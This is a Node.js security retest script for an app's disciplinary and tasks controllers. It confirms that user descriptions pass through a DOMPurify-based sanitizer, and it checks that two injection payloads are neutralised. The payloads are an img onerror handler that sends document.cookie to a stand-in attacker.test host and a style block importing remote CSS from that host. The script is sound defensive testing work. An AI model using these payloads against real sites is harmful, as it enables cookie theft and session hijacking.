/**
 * Node retest: (1) statically confirms the vulnerable controllers now call
 * sanitizePlainText before storage, (2) dynamically re-proves DOMPurify
 * neutralizes the same script/CSS-injection payloads used in the demo.
 * Run: node scripts/xss_css_injection_node_retest.js
 */
const fs = require("fs");
const path = require("path");
const DOMPurify = require("isomorphic-dompurify");

function sanitizePlainText(input) {
  return DOMPurify.sanitize(input, { ALLOWED_TAGS: [], ALLOWED_ATTR: [] }).trim();
}

const disciplinaryControllerSrc = fs.readFileSync(
  path.join(__dirname, "..", "src", "modules", "disciplinary", "disciplinary.controller.ts"),
  "utf8"
);
const tasksControllerSrc = fs.readFileSync(path.join(__dirname, "..", "src", "modules", "tasks", "tasks.controller.ts"), "utf8");

const disciplinary_calls_sanitize = /sanitizePlainText\(description\)/.test(disciplinaryControllerSrc);
const disciplinary_no_raw_encrypt = !/encryptField\(description\)/.test(disciplinaryControllerSrc);
const task_calls_sanitize = /description:\s*description\s*\?\s*sanitizePlainText\(description\)/.test(tasksControllerSrc);

const scriptPayload =
  'Repeated lateness in Q2. <img src=x onerror="fetch(\'https://attacker.test/steal?c=\'+encodeURIComponent(document.cookie))"> Manager notified.';
const cssExfilPayload =
  "Missed deadline on the Q2 report. <style>@import url('https://attacker.test/steal.css');</style> Escalated to HR.";

const disciplinarySanitized = sanitizePlainText(scriptPayload);
const taskSanitized = sanitizePlainText(cssExfilPayload);

const out = {
  source_check: {
    disciplinary_controller_calls_sanitizePlainText: disciplinary_calls_sanitize,
    disciplinary_controller_no_longer_encrypts_raw_input: disciplinary_no_raw_encrypt,
    tasks_controller_calls_sanitizePlainText: task_calls_sanitize,
  },
  payload_neutralization: {
    disciplinary_sanitized_output: disciplinarySanitized,
    disciplinary_script_tag_removed: !disciplinarySanitized.includes("<img") && !disciplinarySanitized.includes("onerror"),
    task_sanitized_output: taskSanitized,
    task_style_block_removed: !taskSanitized.includes("<style") && !taskSanitized.includes("@import"),
    task_exfil_domain_removed: !taskSanitized.includes("attacker.test"),
  },
};

out.pass =
  out.source_check.disciplinary_controller_calls_sanitizePlainText &&
  out.source_check.disciplinary_controller_no_longer_encrypts_raw_input &&
  out.source_check.tasks_controller_calls_sanitizePlainText &&
  out.payload_neutralization.disciplinary_script_tag_removed &&
  out.payload_neutralization.task_style_block_removed &&
  out.payload_neutralization.task_exfil_domain_removed;

fs.writeFileSync(path.join(__dirname, "xss_css_injection_node_retest_evidence.json"), JSON.stringify(out, null, 2));
console.log(JSON.stringify(out, null, 2));
console.log(out.pass ? "PASS" : "FAIL");
process.exit(out.pass ? 0 : 1);
